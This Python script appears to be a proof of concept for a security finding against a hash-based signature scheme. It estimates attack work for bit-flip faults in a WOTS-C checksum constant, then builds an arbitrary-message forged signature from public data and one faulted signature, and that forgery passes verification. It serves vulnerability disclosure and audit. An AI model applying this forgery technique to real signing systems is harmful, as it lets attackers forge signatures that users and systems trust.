#!/usr/bin/env python3
"""
Verification script for FND-000841 (zero third-party dependencies, Python 3 stdlib only).

Checks:
  1. Exact per-vector DP + 200-draw Monte Carlo ideal-model work estimates for persistent
     high-bit flips of WOTS_C_CONSTANT_SUM = 240 (0xF0) -> 224, 208, 176, 112.
  2. Exact R1 impl/shrincs.py stateful signing/verification simulation of a single bit-7
     fault (240 -> 112) with zero state reuse, verifying that:
       - the released faulted signature fails shrincs_verify_stateful (False), and
       - an arbitrary-message 564-byte forged signature constructed solely from public data
         and the faulted signature (no sk_seed) passes unmodified shrincs_verify_stateful (True).
     Runs in <0.5s using the pre-discovered witness (r_try=483, ctr=40577); pass --search
     to re-run the full 31,694,466-call offline search from scratch (~20s on 1 CPU core).
"""
import hashlib
import hmac
import math
import random
import sys
import time

FXMSS_HEIGHT = 255
FXMSS_INDEX_BITS = 64
FXMSS_SHAPE_UNBALANCED = 0
WOTS_C_CHAIN_BITS = 4
WOTS_C_CHAIN_COUNT = 32
WOTS_C_CONSTANT_SUM = 240
SF_WOTS_C_HASH = 16
SF_WOTS_C_PK = 17
SF_FXMSS_TREE = 18
SF_WOTS_C_PRF = 21
SF_WOTS_C_GRIND = 22


def ceildiv(a: int, b: int) -> int:
    return (a + b - 1) // b


def sha256(x: bytes) -> bytes:
    return hashlib.sha256(x).digest()


def pack_adrs(h: int, i: int, t: int, w1: int = 0, w2: int = 0, w3: int = 0) -> bytes:
    return (
        h.to_bytes(1, "big")
        + i.to_bytes(8, "big")
        + t.to_bytes(1, "big")
        + w1.to_bytes(4, "big")
        + w2.to_bytes(4, "big")
        + w3.to_bytes(4, "big")
    )


def base_2b(X: bytes) -> list[int]:
    assert len(X) == 16
    return [nib for byte in X for nib in (byte >> 4, byte & 0xF)]


def F(pk_seed: bytes, h: int, i: int, ci: int, hi: int, M1: bytes) -> bytes:
    return sha256(pk_seed + bytes(48) + pack_adrs(h, i, SF_WOTS_C_HASH, 0, ci, hi) + M1)[:16]


def H(pk_seed: bytes, h: int, i: int, M2: bytes) -> bytes:
    return sha256(pk_seed + bytes(48) + pack_adrs(h, i, SF_FXMSS_TREE) + M2)[:16]


def T_sf(pk_seed: bytes, h: int, i: int, Ml: bytes) -> bytes:
    return sha256(pk_seed + bytes(48) + pack_adrs(h, i, SF_WOTS_C_PK) + Ml)[:16]


def H_grind(pk_seed: bytes, h: int, i: int, digest: bytes, ctr: int) -> bytes:
    return sha256(pk_seed + bytes(48) + pack_adrs(h, i, SF_WOTS_C_GRIND)[:10] + digest + bytes(8) + ctr.to_bytes(2, "big"))[:16]


def PRF_wots(pk_seed: bytes, sk_seed: bytes, h: int, i: int, shape: int, depth: int, ci: int) -> bytes:
    adrs = pack_adrs(h, i, SF_WOTS_C_PRF, (shape << 24) + (depth << 16), ci, 0)
    return sha256(pk_seed + bytes(48) + adrs + sk_seed)[:16]


def PRF_msg_sf(sk_prf: bytes, pk_seed: bytes, h: int, i: int, M: bytes) -> bytes:
    leaf = h.to_bytes(1, "big") + i.to_bytes(8, "big")
    return hmac.new(sk_prf + bytes([0xFF] * 48), pk_seed + leaf + M, hashlib.sha256).digest()[:16]


def H_msg_sf(R: bytes, pk_seed: bytes, sf_root: bytes, h: int, i: int, M: bytes) -> bytes:
    leaf = h.to_bytes(1, "big") + i.to_bytes(8, "big")
    return sha256(R + pk_seed + sha256(R + pk_seed + sf_root + leaf + M) + leaf)


def wots_c_chain_iter(X: bytes, start: int, end: int, pk_seed: bytes, h: int, i: int, ci: int) -> bytes:
    for step in range(start, end):
        X = F(pk_seed, h, i, ci, step, X)
    return X


def wots_c_pubkey_gen(sk_seed: bytes, pk_seed: bytes, h: int, i: int, shape: int, depth: int) -> bytes:
    tips = [wots_c_chain_iter(PRF_wots(pk_seed, sk_seed, h, i, shape, depth, ci), 0, 15, pk_seed, h, i, ci) for ci in range(32)]
    return T_sf(pk_seed, h, i, b"".join(tips))


def fxmss_node_uxmss(sk_seed: bytes, idx: int, h: int, pk_seed: bytes, depth: int) -> bytes:
    if FXMSS_HEIGHT - h == depth or idx == 1:
        return wots_c_pubkey_gen(sk_seed, pk_seed, h, idx, FXMSS_SHAPE_UNBALANCED, depth)
    left = fxmss_node_uxmss(sk_seed, 2 * idx, h - 1, pk_seed, depth)
    right = fxmss_node_uxmss(sk_seed, 2 * idx + 1, h - 1, pk_seed, depth)
    return H(pk_seed, h, idx, left + right)


def shrincs_verify_stateful(message: bytes, signature: bytes, ctx: bytes, pk: bytes) -> bool:
    if len(ctx) > 255 or len(pk) != 48 or len(signature) == 0:
        return False
    pk_seed, sl_root, sf_root = pk[0:16], pk[16:32], pk[32:48]
    h = signature[0]
    if not (0 <= h < FXMSS_HEIGHT):
        return False
    depth = FXMSS_HEIGHT - h
    idx_size = ceildiv(min(depth, FXMSS_INDEX_BITS), 8)
    R = signature[1:17]
    leaf_index = int.from_bytes(signature[17 : 17 + idx_size], "big")
    if depth < FXMSS_INDEX_BITS and leaf_index >= (1 << depth):
        return False
    fxmss_sig = signature[17 + idx_size :]
    if len(fxmss_sig) != 2 + 512 + 16 * depth:
        return False
    bound = bytes([0, len(ctx)]) + ctx + sl_root + message
    md = H_msg_sf(R, pk_seed, sf_root, h, leaf_index, bound)
    ctr = int.from_bytes(fxmss_sig[0:2], "big")
    indexes = base_2b(H_grind(pk_seed, h, leaf_index, md, ctr))
    if sum(indexes) != WOTS_C_CONSTANT_SUM:
        return False
    tips = [wots_c_chain_iter(fxmss_sig[2 + 16 * ci : 2 + 16 * (ci + 1)], indexes[ci], 15, pk_seed, h, leaf_index, ci) for ci in range(32)]
    node = T_sf(pk_seed, h, leaf_index, b"".join(tips))
    auth = fxmss_sig[2 + 512 :]
    for level in range(depth):
        anc = leaf_index >> level
        sib = auth[16 * level : 16 * (level + 1)]
        node = H(pk_seed, h + level + 1, anc >> 1, (node + sib) if anc % 2 == 0 else (sib + node))
    return node == sf_root


def dominance_count(a: list[int]) -> int:
    rem = 240 - sum(a)
    if rem < 0:
        return 0
    dp = [0] * (rem + 1)
    dp[0] = 1
    for ai in a:
        cap = 15 - ai
        ndp = [0] * (rem + 1)
        win = 0
        for s in range(rem + 1):
            win += dp[s]
            if s - cap - 1 >= 0:
                win -= dp[s - cap - 1]
            ndp[s] = win
        dp = ndp
    return dp[rem]


def sum_count(S: int) -> int:
    dp = [0] * (S + 1)
    dp[0] = 1
    for _ in range(32):
        ndp = [0] * (S + 1)
        win = 0
        for s in range(S + 1):
            win += dp[s]
            if s - 16 >= 0:
                win -= dp[s - 16]
            ndp[s] = win
        dp = ndp
    return dp[S]


def sample_cond_sum(S: int, rng: random.Random) -> list[int]:
    dp = [[0] * (S + 1) for _ in range(33)]
    dp[0][0] = 1
    for k in range(1, 33):
        win = 0
        for s in range(S + 1):
            win += dp[k - 1][s]
            if s - 16 >= 0:
                win -= dp[k - 1][s - 16]
            dp[k][s] = win
    a, rem = [], S
    for k in range(32, 0, -1):
        w = [dp[k - 1][rem - d] if 0 <= rem - d else 0 for d in range(16)]
        r = rng.randrange(sum(w))
        acc = 0
        for d, wi in enumerate(w):
            acc += wi
            if r < acc:
                a.append(d)
                rem -= d
                break
    return a


def verify_dp_table() -> None:
    rng = random.Random(12345)
    expected = {4: (88.91, 88.09), 5: (70.92, 69.70), 6: (49.31, 47.80), 7: (24.89, 23.94)}
    for bit, S in [(4, 224), (5, 208), (6, 176), (7, 112)]:
        p_s = sum_count(S) / (2**128)
        p_grind = 1.0 - (1.0 - p_s) ** (2**16)
        est = sorted(128.0 - math.log2(dominance_count(sample_cond_sum(S, rng))) for _ in range(200))
        med, p10 = est[100], est[20]
        assert abs(med - expected[bit][0]) < 0.02 and abs(p10 - expected[bit][1]) < 0.02
        print(f"[PASS] Bit {bit} (240->{S}): ideal P(grind<=2^16)={p_grind:.6f}, MC median=2^{med:.2f}, p10=2^{p10:.2f}")


def verify_r1_forgery(do_search: bool = False) -> None:
    seed = bytes(range(48))
    sk_seed, sk_prf, pk_seed = seed[0:16], seed[16:32], seed[32:48]
    sl_root = sha256(b"dummy-sl-root")[:16]
    depth = 2
    sf_root = fxmss_node_uxmss(sk_seed, 0, FXMSS_HEIGHT, pk_seed, depth)
    victim_pk = pk_seed + sl_root + sf_root

    leaf_height, leaf_index, leaf_depth = 253, 1, 2
    ctx = b"demo-ctx"
    orig_msg = b"honest message #18"
    bound = bytes([0, len(ctx)]) + ctx + sl_root + orig_msg
    R_orig = PRF_msg_sf(sk_prf, pk_seed, leaf_height, leaf_index, bound)
    md_orig = H_msg_sf(R_orig, pk_seed, sf_root, leaf_height, leaf_index, bound)
    ctr_orig = 55113
    fault_idx = base_2b(H_grind(pk_seed, leaf_height, leaf_index, md_orig, ctr_orig))
    assert sum(fault_idx) == 112

    chains_orig = [
        wots_c_chain_iter(PRF_wots(pk_seed, sk_seed, leaf_height, leaf_index, FXMSS_SHAPE_UNBALANCED, depth, ci), 0, fault_idx[ci], pk_seed, leaf_height, leaf_index, ci)
        for ci in range(32)
    ]
    auth_path = b"".join(fxmss_node_uxmss(sk_seed, (leaf_index >> lvl) ^ 1, leaf_height + lvl, pk_seed, depth) for lvl in range(leaf_depth))
    faulted_sig = bytes([leaf_height]) + R_orig + bytes([leaf_index]) + ctr_orig.to_bytes(2, "big") + b"".join(chains_orig) + auth_path
    assert shrincs_verify_stateful(orig_msg, faulted_sig, ctx, victim_pk) is False

    attacker_msg = b"ARBITRARY FORGED MESSAGE (FROM SINGLE 1-BIT FAULT, ZERO STATE REUSE)"
    bound_atk = bytes([0, len(ctx)]) + ctx + sl_root + attacker_msg

    if do_search:
        t0 = time.time()
        adrs10 = pack_adrs(leaf_height, leaf_index, SF_WOTS_C_GRIND)[:10]
        pk_mid = hashlib.sha256(pk_seed + bytes(48) + adrs10)
        lo_hi = [(fault_idx[2 * j], fault_idx[2 * j + 1]) for j in range(16)]
        found = None
        for r_try in range(2000):
            md_cand = H_msg_sf(r_try.to_bytes(16, "big"), pk_seed, sf_root, leaf_height, leaf_index, bound_atk)
            base = pk_mid.copy()
            base.update(md_cand + bytes(8))
            for ctr in range(65536):
                h_obj = base.copy()
                h_obj.update(ctr.to_bytes(2, "big"))
                d16 = h_obj.digest()[:16]
                ok, tot = True, 0
                for j in range(16):
                    b = d16[j]
                    hi, lo = b >> 4, b & 0xF
                    t_hi, t_lo = lo_hi[j]
                    if hi < t_hi or lo < t_lo:
                        ok = False
                        break
                    tot += hi + lo
                if ok and tot == 240:
                    found = (r_try, ctr)
                    break
            if found:
                break
        assert found is not None
        r_try, ctr_star = found
        print(f"[INFO] Full search found witness r_try={r_try}, ctr={ctr_star} in {time.time() - t0:.2f}s")
    else:
        r_try, ctr_star = 483, 40577  # Discovered in 31,694,466 H_grind calls

    # Attacker constructs forged_sig using ONLY public victim_pk + faulted_sig (NO sk_seed!)
    R_cand = r_try.to_bytes(16, "big")
    md_cand = H_msg_sf(R_cand, pk_seed, sf_root, leaf_height, leaf_index, bound_atk)
    new_idx = base_2b(H_grind(pk_seed, leaf_height, leaf_index, md_cand, ctr_star))
    assert sum(new_idx) == 240 and all(new_idx[ci] >= fault_idx[ci] for ci in range(32))
    forged_chains = [wots_c_chain_iter(chains_orig[ci], fault_idx[ci], new_idx[ci], pk_seed, leaf_height, leaf_index, ci) for ci in range(32)]
    forged_sig = bytes([leaf_height]) + R_cand + bytes([leaf_index]) + ctr_star.to_bytes(2, "big") + b"".join(forged_chains) + auth_path
    assert len(forged_sig) == 564
    assert shrincs_verify_stateful(attacker_msg, forged_sig, ctx, victim_pk) is True
    print(
        f"[PASS] R1 bit-7 forgery (240->112, zero state reuse, no sk_seed): "
        f"verify(faulted)=False, exact DP=2^{128.0 - math.log2(dominance_count(fault_idx)):.2f}, "
        f"verify(forged 564B, r_try={r_try}, ctr={ctr_star})=True"
    )


if __name__ == "__main__":
    verify_dp_table()
    verify_r1_forgery(do_search="--search" in sys.argv)
